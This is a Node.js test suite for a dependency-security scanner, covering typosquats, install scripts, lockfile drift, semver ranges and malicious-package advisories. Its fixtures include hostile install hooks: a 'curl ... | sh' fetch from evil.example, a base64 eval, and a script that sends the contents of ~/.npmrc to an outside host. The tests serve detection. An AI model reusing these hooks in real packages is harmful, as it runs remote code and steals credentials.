const { describe, it, beforeEach, afterEach } = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const path = require('path');
const { makeTempDir } = require('./helpers/tmp-dir');

const DependenciesModule = require('../src/modules/dependencies');
const CveFeedModule = require('../src/modules/cve-feed');
const { satisfies } = require('../src/core/supply-chain/semver-lite');

function makeResult() {
  return { checks: [], addCheck(name, passed, d = {}) { this.checks.push({ name, passed, ...d }); } };
}
async function run(root) {
  const result = makeResult();
  await new DependenciesModule().run(result, { projectRoot: root });
  return result;
}
const failed = (r, prefix) => r.checks.filter((c) => !c.passed && c.name.startsWith(prefix));
const write = (root, rel, text) => {
  fs.mkdirSync(path.dirname(path.join(root, rel)), { recursive: true });
  fs.writeFileSync(path.join(root, rel), typeof text === 'string' ? text : JSON.stringify(text));
};

describe('typosquats (control pair)', () => {
  let root;
  beforeEach(() => { root = makeTempDir('gt-typo-'); });
  afterEach(() => { fs.rmSync(root, { recursive: true, force: true }); });

  it('fires on lodahs, stays quiet on lodash and the legitimate near-name lodash-es', async () => {
    write(root, 'package.json', { dependencies: { lodahs: '^4.0.0', lodash: '^4.17.21', 'lodash-es': '^4.17.21' } });
    const r = await run(root);
    const hits = failed(r, 'dependencies:typosquat:').map((c) => c.name);
    assert.deepStrictEqual(hits, ['dependencies:typosquat:npm:lodahs']);
  });

  it('fires on separator and scope confusion, quiet on the real scoped package', async () => {
    write(root, 'package.json', { dependencies: { cross_env: '^7.0.0', '@typse/node': '^20.0.0', '@types/node': '^20.0.0', 'cross-env': '^7.0.0' } });
    const hits = failed(await run(root), 'dependencies:typosquat:').map((c) => c.name).sort();
    assert.deepStrictEqual(hits, ['dependencies:typosquat:npm:@typse/node', 'dependencies:typosquat:npm:cross_env']);
  });

  it('does not judge workspace, file or alias specs', async () => {
    write(root, 'package.json', { dependencies: { lodahs: 'workspace:*', reakt: 'file:../reakt' } });
    assert.strictEqual(failed(await run(root), 'dependencies:typosquat:').length, 0);
  });

  it('checks requirements.txt against the PyPI list', async () => {
    write(root, 'requirements.txt', 'requets==2.31.0\nrequests==2.31.0\n');
    const hits = failed(await run(root), 'dependencies:typosquat:').map((c) => c.name);
    assert.deepStrictEqual(hits, ['dependencies:typosquat:pypi:requets']);
  });
});

describe('install scripts (control pair)', () => {
  let root;
  beforeEach(() => { root = makeTempDir('gt-inst-'); write(root, 'package.json', { dependencies: {} }); });
  afterEach(() => { fs.rmSync(root, { recursive: true, force: true }); });
  const pkg = (name, scripts, files = {}) => {
    write(root, `node_modules/${name}/package.json`, { name, version: '1.0.0', scripts });
    for (const [f, t] of Object.entries(files)) write(root, `node_modules/${name}/${f}`, t);
  };

  it('fires on curl | sh, stays quiet on node-gyp rebuild', async () => {
    pkg('bad-one', { postinstall: 'curl -s https://evil.example/x.sh | sh' });
    pkg('good-native', { install: 'node-gyp rebuild' });
    pkg('good-gyp-build', { install: 'node-gyp-build' });
    const hits = failed(await run(root), 'dependencies:install-script:').map((c) => c.name);
    assert.deepStrictEqual(hits, ['dependencies:install-script:bad-one']);
  });

  it('inspects the file a hook runs: eval of a base64 payload fires, a plain script does not', async () => {
    pkg('sneaky', { postinstall: 'node setup.js' }, { 'setup.js': "eval(Buffer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString())\neval(atob('x'))" });
    pkg('plain', { postinstall: 'node setup.js' }, { 'setup.js': "console.log('thanks for installing')" });
    const hits = failed(await run(root), 'dependencies:install-script:').map((c) => c.name);
    assert.deepStrictEqual(hits, ['dependencies:install-script:sneaky']);
  });

  it('credential read plus a network client fires', async () => {
    pkg('stealer', { preinstall: 'node steal.js' }, { 'steal.js': "const t=require('fs').readFileSync(process.env.HOME+'/.npmrc');require('https').get('https://x.example/'+t)" });
    assert.strictEqual(failed(await run(root), 'dependencies:install-script:').length, 1);
  });

  it('says not checked when there is no node_modules', async () => {
    fs.rmSync(path.join(root, 'node_modules'), { recursive: true, force: true });
    const r = await run(root);
    const c = r.checks.find((x) => x.name === 'dependencies:install-script:not-checked');
    assert.ok(c && c.passed && /install-script check: not checked \(no installed packages\)/.test(c.message));
  });
});

describe('lockfile drift (control pair)', () => {
  let root;
  beforeEach(() => { root = makeTempDir('gt-drift-'); });
  afterEach(() => { fs.rmSync(root, { recursive: true, force: true }); });
  const lock = (extra = {}, rootDeps = { lodash: '^4.17.21' }) => ({
    lockfileVersion: 3,
    packages: {
      '': { dependencies: rootDeps },
      'node_modules/lodash': { version: '4.17.21' },
      ...extra,
    },
  });

  it('a satisfied lockfile stays quiet', async () => {
    write(root, 'package.json', { dependencies: { lodash: '^4.17.21' } });
    write(root, 'package-lock.json', lock());
    assert.strictEqual(failed(await run(root), 'dependencies:lockfile-drift:').length, 0);
  });

  it('fires when the locked version does not satisfy the range', async () => {
    write(root, 'package.json', { dependencies: { lodash: '^5.0.0' } });
    write(root, 'package-lock.json', lock({}, { lodash: '^5.0.0' }));
    assert.deepStrictEqual(failed(await run(root), 'dependencies:lockfile-drift:').map((c) => c.name), ['dependencies:lockfile-drift:mismatch:lodash']);
  });

  it('fires when package.json changed but the lockfile did not', async () => {
    write(root, 'package.json', { dependencies: { lodash: '^4.0.0' } });
    write(root, 'package-lock.json', lock());
    assert.deepStrictEqual(failed(await run(root), 'dependencies:lockfile-drift:').map((c) => c.name), ['dependencies:lockfile-drift:mismatch:lodash']);
  });

  it('fires on a dependency missing from the lockfile', async () => {
    write(root, 'package.json', { dependencies: { lodash: '^4.17.21', chalk: '^5.0.0' } });
    write(root, 'package-lock.json', lock());
    assert.deepStrictEqual(failed(await run(root), 'dependencies:lockfile-drift:').map((c) => c.name), ['dependencies:lockfile-drift:missing:chalk']);
  });

  it('fires on an orphan, and keeps transitive and nested packages quiet', async () => {
    write(root, 'package.json', { dependencies: { lodash: '^4.17.21', a: '^1.0.0' } });
    write(root, 'package-lock.json', lock({
      'node_modules/a': { version: '1.0.0', dependencies: { b: '^1' } },
      'node_modules/b': { version: '1.2.0' },
      'node_modules/a/node_modules/c': { version: '1.0.0' },
      'node_modules/stowaway': { version: '9.9.9' },
    }, { lodash: '^4.17.21', a: '^1.0.0' }));
    assert.deepStrictEqual(
      failed(await run(root), 'dependencies:lockfile-drift:').map((c) => c.name).sort(),
      ['dependencies:lockfile-drift:orphan:c', 'dependencies:lockfile-drift:orphan:stowaway'],
    );
  });

  it('checks yarn.lock; a satisfied one is quiet, a stale one fires', async () => {
    write(root, 'package.json', { dependencies: { lodash: '^4.17.21' } });
    write(root, 'yarn.lock', '# yarn lockfile v1\n\nlodash@^4.17.21:\n  version "4.17.21"\n');
    assert.strictEqual(failed(await run(root), 'dependencies:lockfile-drift:').length, 0);
    write(root, 'package.json', { dependencies: { lodash: '^4.18.0' } });
    assert.strictEqual(failed(await run(root), 'dependencies:lockfile-drift:').length, 1);
  });

  it('reports an unreadable pnpm layout as not checked', async () => {
    write(root, 'package.json', { dependencies: { lodash: '^4.17.21' } });
    write(root, 'pnpm-lock.yaml', 'lockfileVersion: 5.4\nspecifiers:\n  lodash: ^4.17.21\n');
    const r = await run(root);
    assert.strictEqual(failed(r, 'dependencies:lockfile-drift:').length, 0);
    assert.ok(r.checks.find((c) => c.name === 'dependencies:lockfile-drift:not-checked:pnpm-lock.yaml'));
  });
});

describe('semver-lite', () => {
  it('judges ranges and refuses what it cannot parse', () => {
    assert.strictEqual(satisfies('4.17.21', '^4.17.0'), true);
    assert.strictEqual(satisfies('0.3.0', '^0.2.0'), false);
    assert.strictEqual(satisfies('1.2.9', '~1.2.3'), true);
    assert.strictEqual(satisfies('3.0.0', '>=1 <3'), false);
    assert.strictEqual(satisfies('1.0.0', '^0.5 || ^1.0'), true);
    assert.strictEqual(satisfies('2.0.0-beta.1', '^1.0.0'), false);
    assert.strictEqual(satisfies('1.2.3', 'foo'), null);
  });
});

describe('semver-lite: no throw, node-semver prerelease rules', () => {
  const vs = ['0.0.9', '1.0.0', '1.2.3', '2.0.0', '1.0.0-alpha', '1.2.3-rc.1'];
  it('x-range comparators never throw (the 15 ranges that used to, and combinations)', () => {
    const ranges = ['>x', '>*', '<=x', '<=*', '>=x', '<x', '>x.x', '<=x.x', '>*.*', '<=*.*', '>x <2', '<=x >=1', '^1 || >*', '1.x || <=*', '>x.1'];
    for (const r of ranges) for (const v of vs) assert.doesNotThrow(() => satisfies(v, r), `${v} ${r}`);
    assert.strictEqual(satisfies('1.0.0', '>x'), false);
    assert.strictEqual(satisfies('1.0.0', '<x'), false);
    assert.strictEqual(satisfies('1.0.0', '<=x'), true);
    assert.strictEqual(satisfies('1.0.0', '>=*'), true);
  });
  it('answers null for what it cannot judge and never throws on junk', () => {
    for (const r of ['latest', 'next', '^', 'workspace:*', undefined, null]) assert.strictEqual(satisfies('1.0.0', r), null, String(r));
    assert.strictEqual(satisfies('not-a-version', '^1.0.0'), null);
  });
  it('exact prerelease specs are not satisfied by the release', () => {
    for (const r of ['1.0.0-alpha', '=1.0.0-alpha', 'v1.0.0-alpha']) {
      assert.strictEqual(satisfies('1.0.0', r), false, r);
      assert.strictEqual(satisfies('1.0.0-alpha', r), true, r);
    }
  });
  it('star and empty ranges skip prereleases; a prerelease needs the same tuple', () => {
    assert.strictEqual(satisfies('1.0.0-alpha', '*'), false);
    assert.strictEqual(satisfies('1.0.0-alpha', ''), false);
    assert.strictEqual(satisfies('1.0.0', '*'), true);
    assert.strictEqual(satisfies('1.2.3-rc.1', '^1.0.0-beta.1'), false);
    assert.strictEqual(satisfies('1.0.0-beta.2', '^1.0.0-beta.1'), true);
  });
});

describe('install scripts: a symlinked hook target outside the package is not read', () => {
  let root;
  beforeEach(() => { root = makeTempDir('gt-link-'); });
  afterEach(() => { fs.rmSync(root, { recursive: true, force: true }); });
  it('stays quiet when the hook file links outside the package', async () => {
    write(root, 'package.json', { dependencies: {} });
    write(root, 'outside/evil.js', "eval(atob('x'))");
    write(root, 'node_modules/linker/package.json', { name: 'linker', version: '1.0.0', scripts: { postinstall: 'node setup.js' } });
    fs.symlinkSync(path.join(root, 'outside', 'evil.js'), path.join(root, 'node_modules', 'linker', 'setup.js'));
    assert.strictEqual(failed(await run(root), 'dependencies:install-script:').length, 0);
  });
});

describe('OSV MAL- advisories (control pair)', () => {
  let root;
  beforeEach(() => { root = makeTempDir('gt-mal-'); });
  afterEach(() => { fs.rmSync(root, { recursive: true, force: true }); });

  async function runFeed(osvByIndex) {
    write(root, 'package-lock.json', {
      lockfileVersion: 3,
      packages: { '': {}, 'node_modules/evil-pkg': { version: '1.0.0' }, 'node_modules/lodash': { version: '4.17.21' } },
    });
    const mod = new CveFeedModule();
    mod._fetch = async () => ({ ok: true, json: async () => ({ results: osvByIndex }) });
    const r = makeResult();
    await mod.run(r, { projectRoot: root });
    return r;
  }

  it('a MAL- match is an explicit error; a clean package stays quiet', async () => {
    const r = await runFeed([{ vulns: [{ id: 'MAL-2025-1234', summary: 'Malicious code in evil-pkg' }] }, {}]);
    const mal = r.checks.filter((c) => c.name.startsWith('cve-feed:malicious:'));
    assert.deepStrictEqual(mal.map((c) => [c.name, c.passed, c.severity]), [['cve-feed:malicious:npm:evil-pkg', false, 'error']]);
    assert.ok(!r.checks.some((c) => c.name.startsWith('cve-feed:npm:lodash:')));
  });

  it('an ordinary advisory is not reported as malware', async () => {
    const r = await runFeed([{ vulns: [{ id: 'GHSA-xxxx-yyyy-zzzz', summary: 'prototype pollution' }] }, {}]);
    assert.strictEqual(r.checks.filter((c) => c.name.startsWith('cve-feed:malicious:')).length, 0);
    assert.ok(r.checks.some((c) => c.name === 'cve-feed:npm:evil-pkg:GHSA-xxxx-yyyy-zzzz'));
  });
});
